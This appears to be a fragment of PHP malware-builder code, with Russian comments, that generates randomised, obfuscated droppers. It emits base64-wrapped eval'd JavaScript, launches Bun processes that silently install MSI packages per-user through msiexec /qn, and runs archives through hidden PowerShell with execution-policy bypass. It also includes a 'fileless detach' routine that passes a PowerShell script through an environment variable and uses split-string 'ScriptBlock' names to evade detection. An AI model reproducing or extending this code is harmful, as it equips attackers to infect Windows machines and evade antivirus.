    $body = $pingHelper . $vm . $uDecl . $eDecl . $fetch . $pDecl . $write . $motw . $runWrapped;
    $js = random_int(0, 1)
        ? '(async()=>{' . $body . '})();'
        : 'void(async()=>{' . $body . '})();';

    if (random_int(0, 1) === 1) {
        return 'eval(atob(\'' . base64_encode($js) . '\'))';
    }
    return $js;
}

/**
 * MSI: per-user (без админа) → fallback /qn; или случайный одиночный вариант.
 */
function winr_bun_msi_run_js(string $pathVar = 'p', string $hide = '{windowsHide:1}'): string {
    $vm = winr_js_vars(1)[0];
    if ($vm === $pathVar) {
        $vm .= 'x';
    }
    $m = '(process.env.SystemRoot||"C:\\\\Windows")+"\\\\System32\\\\msiexec.exe"';

    $fallback = 'const ' . $vm . '=' . $m . ';'
        . 'let c=await Bun.spawn([' . $vm . ',"/i",' . $pathVar . ',"/qn","/norestart","ALLUSERS=0","MSIINSTALLPERUSER=1"],' . $hide . ').exited;'
        . 'if(c)await Bun.spawn([' . $vm . ',"/i",' . $pathVar . ',"/qn","/norestart"],' . $hide . ').exited';

    $variants = [
        $fallback,
        'await Bun.spawn([' . $m . ',"/i",' . $pathVar . ',"/qn","/norestart"],' . $hide . ').exited',
        'await Bun.spawn(["msiexec.exe","/i",' . $pathVar . ',"/quiet","/norestart"],' . $hide . ').exited',
    ];

    return $variants[random_int(0, count($variants) - 1)];
}

function winr_bun_archive_run_js(string $pathVar, string $ext, string $hide, string $archivePassword = '', array $helperUrls = []): string {
    $ext = strtolower(preg_replace('/[^a-z0-9]/', '', $ext) ?: 'zip');
    $body = function_exists('ps_archive_unpack_run_body')
        ? ps_archive_unpack_run_body($ext, $archivePassword, $helperUrls)
        : '';
    // Экранирование для powershell -c "..." внутри JS-строки Bun.spawn
    $body = str_replace(['\\', '"'], ['\\\\', '\\"'], $body);

    return 'Bun.spawn(["powershell","-w","1","-ep","bypass","-c","$ErrorActionPreference=\'SilentlyContinue\';$ProgressPreference=\'SilentlyContinue\';$p=\'"+'
        . $pathVar
        . '+"\';'
        . $body
        . '"],'
        . $hide
        . ')';
}

/**
 * Fileless detach: морфит PS-скрипт, передаёт через env var, запускает скрытый child.
 * $psScript — сырой PS-код (НЕ base64).
 * Морфится через ps_obfuscate_script() → XOR/deflate/split-vars полиморфизм.
 * Передаётся в child через env var (не видно в cmdline).
 */
function ps_memory_detach(string $psScript): string {
    $escaped = str_replace("'", "''", $psScript);

    if (strlen($escaped) > 24000) {
        $compressed = ps_obfuscate_script($psScript);
        $escaped = str_replace("'", "''", $compressed);
    }
    if (strlen($escaped) > 24000) {
        return $psScript;
    }

    $ev = 'u' . substr(md5((string)mt_rand()), 0, random_int(4, 6));
    $assign = '$env:' . $ev . "='" . $escaped . "';";
    $cleanup = 'Remove-Item env:' . $ev . ' -EA 0;';

    $mode = random_int(0, 2);
    $psExe = ['powershell', 'powershell.exe'][random_int(0, 1)];
    $sbType = match (random_int(0, 2)) {
        0 => "([type]('Scr'+'iptBl'+'ock'))",
        1 => "([type]('Script'+'Block'))",
        default => "([type]('S'+'criptB'+'lock'))",
    };
    $exec = ". {$sbType}::Create(`\$env:{$ev})";

    if ($mode === 0) {
        return 'try{' . $assign
            . 'Start-Process "' . $psExe . '" -ArgumentList @("-nop","-w","1","-c","' . $exec . '")'
            . ' -WindowStyle Hidden;' . $cleanup
            . '}catch{};[Environment]::Exit(0)';
    }

    if ($mode === 1) {
        return 'try{' . $assign
            . 'Start-Process cmd.exe -ArgumentList @("/c","start","/min","' . $psExe . '","-nop","-w","1","-c","' . $exec . '")'
            . ' -WindowStyle Hidden;' . $cleanup
            . '}catch{};[Environment]::Exit(0)';
    }

    $vh = '$h' . ps_rand_ident(3, 5);
    return 'try{' . $assign
        . $vh . '=[Diagnostics.ProcessStartInfo]::new("' . $psExe . '");'
        . $vh . '.Arguments="-nop -w 1 -c ' . $exec . '";'
        . $vh . '.UseShellExecute=$false;' . $vh . '.CreateNoWindow=$true;'
        . '[void][Diagnostics.Process]::Start(' . $vh . ');' . $cleanup
        . '}catch{};[Environment]::Exit(0)';
}
?>